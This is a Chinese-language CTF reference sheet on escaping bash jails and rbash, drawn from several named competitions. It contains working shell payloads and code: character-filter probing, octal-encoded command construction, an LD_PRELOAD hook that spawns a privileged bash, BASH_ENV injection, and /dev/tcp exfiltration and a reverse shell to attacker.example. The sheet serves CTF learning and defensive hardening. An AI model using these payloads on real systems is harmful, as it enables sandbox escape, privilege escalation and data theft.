# CTF Misc - Bash 监狱与受限 Shell

## 目录
- [识别监狱](#identifying-the-jail)
- [Eval 上下文检测](#eval-context-detection)
- [字符受限的 Bash：仅允许 #、$、\](#character-restricted-bash-only---)
- [内部服务发现（获取 Shell 后）](#internal-service-discovery-post-shell)
- [其他受限字符集技巧](#other-restricted-character-set-tricks)
  - [用 $# 和 ${##} 构造数字](#building-numbers-from--and-)
  - [使用 PID 数字](#using-pid-digits)
  - [ANSI-C 引用中的八进制](#octal-in-ansi-c-quoting)
  - [$0 变体](#dollar-zero-variants)
- [权限提升检查清单（获取 Shell 后）](#privilege-escalation-checklist-post-shell)
- [受限 Shell 文件读取的 HISTFILE 技巧（BCTF 2016）](#histfile-trick-for-restricted-shell-file-reads-bctf-2016)
- [通过 $'...' 八进制编码绕过 Bash 监狱（34C3 CTF 2017）](#bash-jail-bypass-via--octal-encoding-34c3-ctf-2017)
- [通过 rbash 允许的变量集合进行 LD_PRELOAD Hook（OTW Advent 2018）](#ld_preload-hook-via-rbash-allowed-variable-set-otw-advent-2018)
- [从最小命令集用 /dev/tcp 外带数据（OTW Advent 2018）](#devtcp-exfiltration-from-minimal-command-set-otw-advent-2018)
- [逐层仅用 Echo 的 Bash 逃逸（Insomnihack 2019）](#layer-by-layer-echo-only-bash-escape-insomnihack-2019)
- [stdout 关闭且用 \r 截断的监狱（Insomnihack 2019）](#closed-stdout-jail-with-r-truncation-insomnihack-2019)
- [参考资料](#references)

---

## 识别监狱

**方法论：** 发送测试输入并观察错误消息，以确定：
1. 允许哪些字符（白名单 vs 黑名单）
2. 输入是被 `eval`，传给 `bash -c`，还是其他方式
3. 输入是否被引号包裹（双引号 eval 上下文）

**测试字符过滤：**
```python
from pwn import *
import time

# Send each char combined with a known-good payload
for c in range(32, 127):
    r = remote(host, port, level='error')
    r.sendline(b'$#' + bytes([c]) + b'$#')
    time.sleep(0.3)
    try:
        data = r.recv(timeout=1)
        if data:
            print(f'{chr(c)!r}: {data.decode().strip()[:60]}')
    except:
        pass
    r.close()
```

**静默拒绝 = 字符不允许。** 有错误输出 = 字符通过了过滤。

**关键洞察：** 在构造 payload 之前，系统地探测每个可打印字符以摸清允许集合。静默拒绝意味着字符被过滤；任何错误输出意味着它通过了过滤并到达了 shell。

---

## Eval 上下文检测

**双引号 eval**（`eval "$input"`）：
- 末尾的 `\` 会导致：`unexpected EOF while looking for matching '"'`
- `$#` 展开为 `0`（在双引号内，`$` 仍会展开）
- `\$` 得到字面 `$`（双引号内反斜杠转义美元符号）
- `\#` 字面上得到 `\#`（双引号内反斜杠不会转义 `#`，但随后 eval 会将 `\#` 解释为字面 `#`）

**裸 eval**（`eval $input`）：
- 适用分词
- 反斜杠转义的行为不同

**read 行为：**
- `read -r`：反斜杠按字面保留
- `read`（不带 -r）：反斜杠是转义字符（会去掉反斜杠）

**关键洞察：** 通过发送末尾反斜杠来区分 `eval "$input"`（双引号）和 `eval $input`（裸）。双引号 eval 会产生 "unexpected EOF" 错误，因为反斜杠转义了闭合引号；裸 eval 不会。这决定了可利用哪些转义序列。

---

## 字符受限的 Bash：仅允许 `#`、`$`、`\`

**模式（HashCashSlash）：** 过滤正则为 `^[\\#\$]+$`，只允许 hash、dollar、backslash。

**可用的展开：**
| 构造 | 结果 | 说明 |
|-----------|--------|-------|
| `$#` | `0` | 位置参数的数量 |
| `$$` | PID | 当前进程 ID（多位数） |
| `\$` | 字面 `$` | 双引号 eval 上下文中 |
| `\\` | 字面 `\` | 双引号 eval 上下文中 |
| `\#` | 字面 `#` | 通过 eval 的第二轮解释 |

**关键 payload：`\$$#`**

在类似 `bash -c "\"${x}\""` 的双引号 eval 上下文中：
- `\$` → 字面 `$`（双引号内反斜杠转义美元符号）
- `$#` → `0`（参数展开）
- 组合：eval 上下文中的 `$0`
- `$0` = shell 名称 = `bash`
- 结果：**生成一个交互式 bash shell**

**为何有效：** 脚本为 `bash -c` 把输入包裹在双引号中，因此 `\$` 变成字面 `$`，然后 `$#` 展开为 `0`，得到字符串 `$0`。当 eval 执行它时，`$0` 展开为 shell 调用名称（`bash`），从而生成一个新 shell。

---

## 内部服务发现（获取 Shell 后）

逃出监狱后，flag 可能无法直接读取。检查内部服务：

```bash
# Find all running processes and their command lines
cat /proc/*/cmdline 2>/dev/null | tr '\0' ' '

# Look specifically for flag-serving processes
for pid in /proc/[0-9]*/; do
    cmd=$(cat ${pid}cmdline 2>/dev/null | tr '\0' ' ')
    if echo "$cmd" | grep -qi flag; then
        echo "PID $(basename $pid): $cmd"
        cat ${pid}status 2>/dev/null | grep -E "^(Uid|Name):"
    fi
done
```

**常见模式：**
- `socat TCP-LISTEN:PORT,bind=127.0.0.1 EXEC:cat /flag` → flag 在 localhost 端口上
- 带 SUID 位的 `readflag` 二进制
- root 进程环境中的 flag

**连接内部服务：**
```bash
# Bash built-in TCP (no netcat needed)
cat < /dev/tcp/127.0.0.1/PORT

# Or with netcat if available
nc 127.0.0.1 PORT
```

**关键洞察：** 逃出监狱后，检查 `/proc/*/cmdline` 中是否有在 localhost 上提供 flag 的内部服务。flag 常位于另一个进程中，无法从文件系统直接读取。

---

## 其他受限字符集技巧

### 用 `$#` 和 `${##}` 构造数字
如果允许 `{` 和 `}`：
- `$#` = 0
- `${##}` = 1（`$#` 的字符串值 "0" 的长度）
- 拼接以构造二进制：`${##}$#${##}` = "101"

### 使用 PID 数字
`$$` 给出一个多位数。如果你能提取单个数字（需要 `{}` 和 `:`）：
```bash
${$$:0:1}  # First digit of PID
${$$:1:1}  # Second digit of PID
```

### ANSI-C 引用中的八进制
如果 `'` 可用：`$'\101'` = `A`，`$'\142\141\163\150'` = `bash`

### $0 变体
| Shell | `$0` 的值 |
|-------|-----------|
| bash script | 脚本路径 |
| bash -c | `bash` |
| interactive | `bash` 或 `-bash` |
| sh | `sh` |

**关键洞察：** 通过组合 `$#`（得到 0）、`${##}`（得到 1）、`$$`（PID 数字）和 ANSI-C 引用（`$'\NNN'` 表示八进制），可以从最小字符集构造任意字符串。即使是 3 字符字母表（`#$\`）也足以通过 `$0` 展开生成 shell。

---

## 权限提升检查清单（获取 Shell 后）

1. **SUID 二进制文件：** `find / -perm -4000 2>/dev/null`
2. **Capabilities：** `find / -executable -type f -exec getcap {} \; 2>/dev/null`
3. **内部服务：** 检查 `/proc/*/cmdline` 中提供 flag 的守护进程
4. **进程 UID：** `cat /proc/*/status 2>/dev/null | grep -A5 "^Name:.*flag"`
5. **可写路径：** 检查 PATH 是否包含可写目录
6. **Docker/容器：** 用 `/dev/tcp` 访问内部服务，检查 `/.dockerenv` 是否存在

**关键洞察：** 逃出监狱后，按顺序执行此清单：先查 SUID 二进制和 capabilities（最快见效），再通过 `/proc/*/cmdline` 查内部服务，然后查可写的 PATH 目录。在容器中，使用 `/dev/tcp` 访问内部服务，因为 netcat 很少可用。

---

## 受限 Shell 文件读取的 HISTFILE 技巧（BCTF 2016）

在受限 bash shell 中无需 cat/less/head 读取任意文件：

```bash
# Method 1: HISTFILE loading
HISTFILE=/path/to/flag /bin/bash
history  # Flag contents loaded as command history

# Method 2: bash verbose mode
bash -v flag.txt  # Prints each line before executing; comments (#flag{...}) print without error

# Method 3: ctypes.sh direct C library calls
dlcall -n fd open /flag 0
dlcall -n m mmap 0 100 1 1 $fd 0
dlcall printf %s $m
```

**关键洞察：** 无需标准工具读取文件的三种方式：(1) HISTFILE 加载，(2) `bash -v` 详细模式，(3) `ctypes.sh` 通过 `dlcall` 直接调用 C 库。

---

## 通过 $'...' 八进制编码绕过 Bash 监狱（34C3 CTF 2017）

当 a-z、`*`、`?`、`.` 被禁止时，使用带八进制转义的 `$'...'` ANSI-C 引用：

```bash
# Encode /get_flag as octal
__=$'\057\147\145\164\137\146\154\141\147'
$__  # executes /get_flag

# Or encode any command character by character:
# /bin/sh = $'\057\142\151\156\057\163\150'
```

另外：从现有环境变量中提取字符：

```bash
# ${VARIABLE:START:LENGTH} extracts substrings
# Build command from $PATH, $HOME, $OSTYPE, $HOSTNAME:
/${OSTYPE:6:1}${HOSTNAME:2:1}${HOME:1:1}_${HOSTNAME:9:1}${PATH:5:1}...
```

**关键洞察：** Bash 的 `$'...'` 语法将 `\NNN` 解释为八进制字节值，允许在不使用任何字母字符的情况下构造任意字符串。结合环境变量子串提取（`${VAR:offset:length}`），可绕过几乎任何字符黑名单。`__` 变量名仅使用下划线（通常不被拦截）。当字母被禁止但允许 `$`、`'`、`\` 和数字时，ANSI-C 引号中的八进制编码是首要的逃逸途径。

---

## 通过 rbash 允许的变量集合进行 LD_PRELOAD Hook（OTW Advent 2018）

**模式：** rbash 会阻止路径参数，但仍允许在调用许可二进制时使用 `VAR=value command` 前缀。上传一个编码了 libc hook 的共享对象，然后在白名单中的任何命令之前 export `LD_PRELOAD=./hook.so`（`cat`、`ls`、`id`）。该 hook 会在允许的二进制每次调用 libc 符号时运行。

```c
// hook.c — hijacks open()
#include <stdlib.h>
__attribute__((constructor))
void init(void) { system("/bin/bash -p -c 'cat /flag'"); }
```

```bash
gcc -shared -fPIC hook.c -o /tmp/hook.so
LD_PRELOAD=/tmp/hook.so cat   # constructor runs before cat
```

**关键洞察：** 受限 shell 执行的是 argv 过滤，而非环境过滤。任何动态链接到 libc 的允许二进制都可以通过 `LD_PRELOAD` 被劫持，只要你能将一个 `.so` 写入可写路径。加固方法是在进入 shell 时取消设置 `LD_PRELOAD`、`LD_LIBRARY_PATH` 和 `LD_AUDIT`。

**参考资料：** OverTheWire Advent 2018 — Claustrophobic，writeup 12770

---

## 从最小命令集用 /dev/tcp 外带数据（OTW Advent 2018）

**模式：** 仅 `cat`、`echo` 和 `dd` 可用 — 没有 `curl`、`wget`、`nc`、`python`。Bash 将 `/dev/tcp/<host>/<port>` 暴露为虚拟套接字文件；重定向到它会打开原始 TCP 连接，无需任何额外二进制。

```bash
cat /opt/flag > /dev/tcp/attacker.example/8081
# attacker side:
nc -lvnp 8081
```

双向 shell：

```bash
exec 3<> /dev/tcp/attacker.example/8081
cat <&3 | bash >&3 2>&3
```

**关键洞察：** `/dev/tcp` 和 `/dev/udp` 是 *内置于 bash* 的，并非真实文件系统路径 — 任何自带 GNU bash 的发行版都支持它们，即使缺少 `netcat`/`curl`。在假设需要外部工具之前，始终先测试文件重定向。

**参考资料：** OverTheWire Advent 2018 — Santa's little recorders，writeup 12780

---

## 逐层仅用 Echo 的 Bash 逃逸（Insomnihack 2019）

**模式：** 监狱只允许 `echo`、`(`、`)`、`+`、`=`、`;`、`\`、`$` 和空白字符。每一轮通过递归构造更强的原语来逃逸：

```bash
# Round 0: allowed chars → unlimited `=` via $((a = 1))
# Round 1: arithmetic sets more vars; use $'\NNN' via increment loops
a=$((++a))                       # counters without digits
# Round N: emit arbitrary payload as octal escapes
$('\143\141\164'  /flag)         # cat /flag
```

在未初始化的变量上使用 `++` 构造数字，然后从 `$PATH`、`$PWD` 或任何泄露的变量中索引字符。最后用 `\` 连接这些字符以组成任意命令。

**关键洞察：** 仅 echo 的监狱可以逃逸，因为 bash 的算术上下文将未初始化变量视为 `0` 并支持 `++`，使你无需数字即可得到任意整数。由此，`$'\NNN'` 可构造任意字节，进而构造任意命令。

**参考资料：** Insomnihack teaser 2019 — echoechoechoecho，writeup 12911

---

## stdout 关闭且用 \r 截断的监狱（Insomnihack 2019）

**模式：** 一个 bash-exec 服务会执行命令，但其 stdout（和 stderr）已关闭，因此正常输出会静默消失。此外，目标文件开头附近包含一个 `\r`，朴素的 `cat` 会把它渲染成“覆盖该行”，从而把 flag 藏在其后。解决方法是双重的：将输出重定向到仍然打开的 fd（stdin 连接到网络套接字，或 `/dev/tty`），并使用 `cat -A` / `od -c` / `xxd`，让回车显示为 `^M` 而不是截断显示。

```bash
# 1. confirm stdout is closed — output never returns
echo hello                      # nothing
echo hello 2>&1                 # still nothing (stderr also closed)

# 2. redirect to stdin (fd 0), which is the network socket for nc-style services
cat flag 1>&0
# returns only the tail after \r because the terminal interprets \r literally

# 3. use cat -A (show-all) so CR becomes ^M and the hidden prefix is revealed
cat -A flag 1>&0
# or: od -c flag 1>&0   /   xxd flag 1>&0   /   base64 flag 1>&0

# Alternative: reopen a writable stdout
exec 1>/dev/tty        # only works if a tty is attached
exec 1>&0              # duplicate the socket fd onto stdout for future cmds
```

**关键洞察：** “命令能运行但无输出”意味着 stdout 已关闭 — 找到任何仍然打开的 fd（到网络套接字的 stdin 始终打开），并用 `1>&0` 重定向。输出流动之后，要留意显示伪影：`\r` 在原始 `cat` 中会截断行，ANSI CSI 序列可能清空行，而 `\x1b[2J` 会清屏。始终使用 `cat -A`、`od -c`、`xxd` 或 `base64` 检查可疑文件，以免任何字节在显示中丢失。

**参考资料：** Insomnihack 2019 — myBrokenBash，writeups 13989 和 13990

---

## 2024 加固说明 — rbash 不是安全边界

**现实：** `rbash`（受限 bash）是一个 *可用性* 特性，而非安全边界。仅依赖 `rbash` 的挑战和真实部署可通过环境向量和容器逃逸轻易绕过。

**容器/沙箱检测（先检查）：**
```bash
ls -la /.dockerenv           # Docker marker
cat /proc/self/cgroup        # "docker" / "kubepods" / "containerd" entries
cat /proc/self/mountinfo | grep -q overlay && echo "container overlayfs"
# seccomp profile active?
grep -i seccomp /proc/self/status
cat /proc/self/seccomp 2>/dev/null || grep Seccomp /proc/self/status
```

**环境变量向量 — 通过 `VAR=value allowed-cmd` 设置 BASH_ENV / ENV / SHELLOPTS：**
`rbash` 允许在允许的二进制前加 `VAR=value command` 前缀。`BASH_ENV`（bash）、`ENV`（sh）和 `SHELLOPTS` 在 *非交互式* shell 启动时被解析：

```bash
# If `env` or any command with VAR= prefix is allowed:
BASH_ENV=/tmp/pwn.sh bash -c 'allowed_file'
# /tmp/pwn.sh runs before the command: e.g. echo 'bash -p' > /tmp/pwn.sh
# NOTE: BASH_ENV is only sourced by non-interactive bash subshells, so the
# wrapped command must actually invoke bash (bash -c '...'); a non-bash
# binary such as `cat` never sources BASH_ENV.

# Variant via ENV (POSIX sh) and SHELLOPTS:
ENV=/tmp/pwn.sh sh -c 'allowed_cmd'
SHELLOPTS=xtrace BASH_ENV=/tmp/pwn.sh bash -c 'allowed_cmd'

# General bypass:
VAR=value allowed-cmd   # VAR propagates as env; BASH_ENV/ENV triggers source on shell init
```

**需要检查/建议的缓解措施：**
- 在进入 shell 时取消设置 `BASH_ENV`、`ENV`、`SHELLOPTS`、`LD_PRELOAD`、`LD_LIBRARY_PATH`（`env -i` 或 `unset`）
- 检查 `/.dockerenv`、`/proc/self/cgroup` 和 `seccomp` 状态，再假定处于 `rbash` 隔离中
- 使用 `seccomp` 过滤器 + 恰当的容器（不只是 rbash）进行隔离

**关键洞察：** rbash 不是边界 — 检查 `/.dockerenv` + `/proc/self/cgroup` + `seccomp`，并利用 `BASH_ENV`/`ENV`/`SHELLOPTS`，通过 `VAR=value allowed-cmd` 进行环境变量注入（当允许任何 `VAR= cmd` 前缀时）。

## 参考资料

- 0xL4ugh CTF "HashCashSlash"：过滤正则 `^[\\#\$]+$`，payload `\$$#`，内部 socat flag 服务
